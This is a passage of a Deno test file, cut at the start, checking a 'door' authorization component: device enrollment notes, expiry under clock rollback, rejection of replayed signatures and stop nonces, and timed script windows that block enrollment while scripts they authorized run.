  const w = await world(), { root } = w.box, authority = w.door.authority!, up = clock.up, now = Date.now;
  const before = w.roster.copy(), after = before.after;
  const request = async (label: string) => {
    const browser = await generate(), requestId = random(32), token = random(32), id = b64(requestId);
    const fields = { target: hex(root.party.id), requestId, token, expires: Date.now() + 60_000, label, public: publicBytes(browser.pub) };
    const note = encodeLetNote(fields);
    const late = encodeLetNote({ ...fields, expires: Date.now() + 11 * 60_000 });
    const short = encodeLetNote({ ...fields, requestId: requestId.slice(0, 16) });
    token.fill(0);
    const allow = async (text: string) => authority.ownerEnrollment(w.roster, text, after, await sign(root, "owner enrollment", ownerIntent(after, text)));
    await assertRejects(() => allow(late), "deadline");
    await assertRejects(() => allow(short), "request");
    await allow(note);
    const body = { type: "device.add" as const, key: browser.pub, name: label, after, requestId: id };
    const added = await statement(root, root.id, body);
    const authorize = () => authority.authorize(w.roster, root.id, added.text, added.sig, undefined);
    return { browser, id, body, added, authorize };
  };
  try {
    const a = await request("first"), b = await request("second");
    assert(!authority.allowsEntry(before, root.id, a.body, a.added.sig));
    await a.authorize();
    assert(authority.hasStatement(root.id, a.added.sig));
    assert(authority.allowsEntry(before, root.id, a.body, a.added.sig));
    assert(!authority.allowsEntry(before, root.id, b.body, a.added.sig));
    assert(!authority.allowsEntry(before, root.id, a.body, b.added.sig));
    assertEquals(authority.admission(a.browser.pub, a.id, before).requestId, a.id);
    // A different signature, even over identical fields, cannot spend the approval again.
    const other = await statement(root, root.id, a.body);
    await assertRejects(() => authority.authorize(before, root.id, other.text, other.sig, undefined), "already used");
    await w.put("box", { kind: "computer" }, a.added.text, a.added.sig);
    await assertRejects(b.authorize, "owner approval");
    assert(!authority.allowsEntry(w.roster, root.id, a.body, a.added.sig));
    // Staging expires even if the wall clock is rolled back. Later, reading what was already
    // committed to the signed log still works on a fresh Door with its durable approval record.
    clock.up = () => up() + 120_000;
    Date.now = () => now() - 60_000;
    await assertRejects(() => Promise.resolve(authority.admission(a.browser.pub, a.id, before)), "no prepared enrollment");
    await assertRejects(() => authority.authorize(before, root.id, a.added.text, a.added.sig, undefined), "no prepared enrollment");
    Date.now = () => now() + 120_000;
    const restarted = await w.open("owner-replay");
    try {
      assertEquals([...(await restarted.reading()).roster.devices.keys()], [w.laptop.id, a.browser.id]);
      assert(restarted.authority!.hasStatement(root.id, a.added.sig));
      await assertRejects(() => Promise.resolve(restarted.authority!.admission(a.browser.pub, a.id, before)), "no prepared enrollment");
    } finally {
      restarted.close();
    }
  } finally {
    clock.up = up;
    Date.now = now;
    w.door.close();
    w.close();
    await Deno.remove(w.dir, { recursive: true });
  }
});

Deno.test("door: ownerEnrollment is refused while a timed script window is open or running, and allowed during an explicit one-time host script", async () => {
  const w = await world(), { root } = w.box;
  const sock = `${w.dir}/door.sock`, stop = new AbortController(), ready = Promise.withResolvers<void>();
  const serving = serveDoor(w.door, sock, {}, ready.resolve, stop.signal);
  const rpc = doorClient(sock);
  const browsers = await Promise.all([generate(), generate(), generate()]);
  const makeRequest = async (browser: Awaited<ReturnType<typeof generate>>, label: string) => {
    const requestId = random(32), token = random(32);
    const text = encodeLetNote({ target: hex(root.party.id), requestId, token, expires: Date.now() + 60_000, label, public: publicBytes(browser.pub) });
    token.fill(0);
    const after = w.roster.after;
    const sig = await sign(root, "owner enrollment", ownerIntent(after, text));
    return { text, after, sig };
  };
  try {
    await Promise.race([ready.promise, serving]);
    // 1. Open a 60-minute timed host window: ownerEnrollment is refused even when no script is executing.
    const opener = await w.ask("echo open-window");
    await w.grant(opener.hash, "you", 60);
    await w.run(opener.hash);
    const duringWindow = await makeRequest(browsers[0], "Chrome on Linux");
    await assertRejects(() => rpc.ownerEnrollment(duringWindow.text, duringWindow.after, duringWindow.sig), "timed script window");
    assert(await w.door.timedWindowActive());

    // 2. Start a script covered by that timed window, then revoke the window while the script is still running:
    //    timedWindowActive stays true until that window-authorized script finishes.
    const covered = await w.ask("sleep 2; echo window-script");
    let off = () => {};
    const started = new Promise<void>((ok) => off = w.door.follow((s) => body(s).type === "start" && body(s).request === covered.hash && ok()));
    const runningWindow = w.run(covered.hash);
    await started;
    off();
    await w.state(w.laptop, { type: "revoke", request: opener.hash });
    const whileRunning = await makeRequest(browsers[1], "Firefox on Linux");
    assert(await w.door.timedWindowActive(), "still active while window-started script runs");
    await assertRejects(() => rpc.ownerEnrollment(whileRunning.text, whileRunning.after, whileRunning.sig), "timed script window");
    await runningWindow;
    assert(!await w.door.timedWindowActive());

    // 3. Explicit one-time "Run once" host script (no window grant): ownerEnrollment succeeds while it runs.
    const oneTime = await w.ask("sleep 2; echo one-time");
    await w.decide(oneTime.hash, true);
    let offOne = () => {};
    const oneStarted = new Promise<void>((ok) => offOne = w.door.follow((s) => body(s).type === "start" && body(s).request === oneTime.hash && ok()));
    const runningOneTime = w.run(oneTime.hash);
    await oneStarted;
    offOne();
    assert(!await w.door.timedWindowActive());
    const explicit = await makeRequest(browsers[2], "Safari on Mac");
    await rpc.ownerEnrollment(explicit.text, explicit.after, explicit.sig);
    await runningOneTime;
  } finally {
    stop.abort();
    await serving;
    await w.door.shutdown();
    w.door.close();
    w.close();
    await Deno.remove(w.dir, { recursive: true });
  }
});

Deno.test("door: the script that opened a window counts until it ends, and what a window's script left running counts for as long as it lives, also for a door started again", async () => {
  const w = await world();
  let door = w.door;
  const begun = async (hash: string) => {
    let off = () => {};
    const started = new Promise<void>((ok) => off = door.follow((s) => body(s).type === "start" && body(s).request === hash && ok()));
    const running = w.run(hash);
    await started;
    off();
    return running;
  };
  const left: number[] = [];
  try {
    // the window is ended while the very script that opened it still runs
    const opener = await w.ask("sleep 2; echo opened");
    await w.grant(opener.hash, "you", 60);
    const running = begun(opener.hash);
    await sleep(500);
    await w.state(w.laptop, { type: "revoke", request: opener.hash });
    await door.reading();
    assert(await door.timedWindowActive(), "the script that opened the window still runs");
    assertEquals(said((await running).result).output, "opened\n");
    assert(!await door.timedWindowActive());

    // what a one-time approval left running is no window's
    const once = await w.ask("sleep 30 >/dev/null 2>&1 & sleep 0.3; echo $!");
    await w.decide(once.hash, true);
    const kept = said((await w.run(once.hash)).result);
    left.push(+kept.output!);
    assertEquals([kept.outcome, kept.left], ["ran", true]);
    assert(!await door.timedWindowActive());

    // what the window's own script and one that ran under it left running is, after both have ended and so has the window
    const first = await w.ask("sleep 30 >/dev/null 2>&1 & sleep 0.3; echo $!");
    await w.grant(first.hash, "you", 60);
    const under = await w.ask("sleep 30 >/dev/null 2>&1 & sleep 0.3; echo $!");
    const pids: number[] = [];
    for (const hash of [first.hash, under.hash]) {
      const r = said((await w.run(hash)).result);
      assertEquals([r.outcome, r.left], ["ran", true]);
      pids.push(+r.output!);
      left.push(+r.output!);
    }
    await w.state(w.laptop, { type: "revoke", request: first.hash });
    await door.reading();
    assert(await door.timedWindowActive(), "both left something running");

    // a door started again finds them by its own record, one after the other
    await door.shutdown();
    door.close();
    door = await w.open();
    await door.reading();
    assert(await door.timedWindowActive(), "after a restart of the door");
    const gone = async () => {
      for (let i = 0; i < 40 && await door.timedWindowActive(); i++) await sleep(50);
      return !await door.timedWindowActive();
    };
    Deno.kill(pids[0], "SIGKILL");
    await sleep(200);
    assert(await door.timedWindowActive(), "the other one still runs");
    Deno.kill(pids[1], "SIGKILL");
    assert(await gone(), "nothing of a window is left");
  } finally {
    for (const pid of left) {
      try {
        Deno.kill(pid, "SIGKILL");
      } catch { /* ended above */ }
    }
    await door.shutdown();
    door.close();
    w.close();
    await Deno.remove(w.dir, { recursive: true });
  }
});

Deno.test("door: an enrollment it holds runs out by the computer's running time as well as by its note's time of day: with the clock set back, a note given a minute holds for a minute of running time, and then nothing of it is taken", async () => {
  const w = await world(), authority = w.door.authority!, phone = await generate(), now = Date.now, up = clock.up;
  const requestId = random(32), id = b64(requestId), request = await letRequest(id);
  const note = encodeLetNote({ target: hex(w.box.root.party.id), requestId, token: random(32), expires: Date.now() + 60_000, label: "phone", public: publicBytes(phone.pub) });
  /** The laptop lets the phone in by its note: sealed for the door's offer, under a grant of its own. */
  const letting = async () => {
    const sealed = await seal(w.laptop, await authority.offer(w.roster, w.laptop.id, request, "let-note"), note, { root: w.box.root.pub, doorKeyD: doorKey(w.laptop), purpose: "let-note" });
    const ch = await authority.issue(w.roster, w.laptop.id, "let");
    const grant = encodeSignedGrant(await signGrant(w.laptop.party, doorKey(w.laptop), {
      action: "let", boxFp: w.box.root.party.fp, argsDigest: await grantArgs("let", requestId, unb64(await sealHash(sealed))),
      rosterHead: unb64(w.roster.after), challenge: unb64(ch.challenge), bootId: unb64(ch.bootId), expiresMs: ch.expiresMs,
    }));
    return () => authority.let(w.roster, w.laptop.id, id, sealed, grant);
  };
  const first = await letting(), admitted = await first();
  assertEquals([authority.admission(phone.pub, id), await first()], [admitted, admitted]);
  const add = await statement(w.laptop, w.box.id, { type: "device.add", key: phone.pub, name: "phone", after: w.roster.after, requestId: id });
  // the computer runs on for the note's minute, and its clock is set back by as much: by the time of day, the note was
  // made a moment ago
  clock.up = () => up() + 60_000;
  Date.now = () => now() - 60_000;
  try {
    await assertRejects(() => Promise.resolve().then(() => authority.admission(phone.pub, id)), "the device has no prepared enrollment");
    await assertRejects(() => authority.authorize(w.roster, w.laptop.id, add.text, add.sig, undefined), "the device has no prepared enrollment");
    await assertRejects(first, "enrollment intent already used");
    await assertRejects(await letting(), "note: expired");
  } finally {
    Date.now = now;
    clock.up = up;
  }
});

Deno.test("door: a stop of a device's agent is taken once per Door boot, whatever the clock or uptime says", async () => {
  const w = await world(), now = Date.now, up = clock.up, nonce = b64(random(32));
  const frame = { t: "stop" as const, target: "lead", nonce, sig: await sign(w.laptop, "stop", stopText(w.box.id, "lead", nonce)) };
  await w.door.authorizeStop(w.laptop.id, frame);
  await assertRejects(() => w.door.authorizeStop(w.laptop.id, frame), "invalid or repeated stop request");
  try {
    // Replaying the same stop nonce stays rejected across both wall-clock jumps and monotonic uptime > 5 minutes.
    Date.now = () => now() + 5 * 60_000;
    await assertRejects(() => w.door.authorizeStop(w.laptop.id, frame), "invalid or repeated stop request");
    clock.up = () => up() + 5 * 60_000;
    await assertRejects(() => w.door.authorizeStop(w.laptop.id, frame), "invalid or repeated stop request");
    // A fresh stop nonce from the same device is still accepted.
    const nextNonce = b64(random(32));
    const nextFrame = { t: "stop" as const, target: "lead", nonce: nextNonce, sig: await sign(w.laptop, "stop", stopText(w.box.id, "lead", nextNonce)) };
    await w.door.authorizeStop(w.laptop.id, nextFrame);
  } finally {
    Date.now = now;
    clock.up = up;
  }
});
